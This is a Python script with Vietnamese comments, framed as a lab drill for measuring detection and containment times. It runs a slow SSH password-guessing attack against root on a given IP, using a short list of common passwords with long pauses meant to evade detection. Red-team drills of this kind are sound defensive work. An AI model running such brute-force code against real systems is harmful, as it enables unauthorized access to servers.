#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Kịch bản C: Diễn tập tấn công dò mật khẩu SSH tốc độ chậm (Low-and-Slow).

Chỉ sử dụng trong mạng nội bộ phòng thí nghiệm có kiểm soát để đo MTTD/MTTC.
Cách chạy:
    python3 scripts/low_and_slow_ssh.py <IP_MAY_CHU_LAB> [PORT=22] [DELAY_SEC=25]
"""

import sys
import time
import paramiko


def main() -> None:
  if len(sys.argv) < 2:
    print("Cách dùng: python3 low_and_slow_ssh.py <IP_MAY_CHU_LAB> [PORT] [DELAY_SEC]")
    sys.exit(1)

  target_ip = sys.argv[1]
  port = int(sys.argv[2]) if len(sys.argv) > 2 else 22
  delay = int(sys.argv[3]) if len(sys.argv) > 3 else 25

  passwords = [
      "123456",
      "password",
      "admin123",
      "ubuntu2026",
      "root123",
      "qwerty",
      "letmein",
  ]

  for idx, pwd in enumerate(passwords, 1):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
      print(
          f"[{time.strftime('%H:%M:%S')}] Lần thử {idx}: root/{pwd}",
          flush=True,
      )
      client.connect(
          target_ip, port=port, username="root", password=pwd, timeout=5
      )
    except Exception:
      pass
    finally:
      client.close()
    if idx < len(passwords):
      time.sleep(delay)


if __name__ == "__main__":
  main()
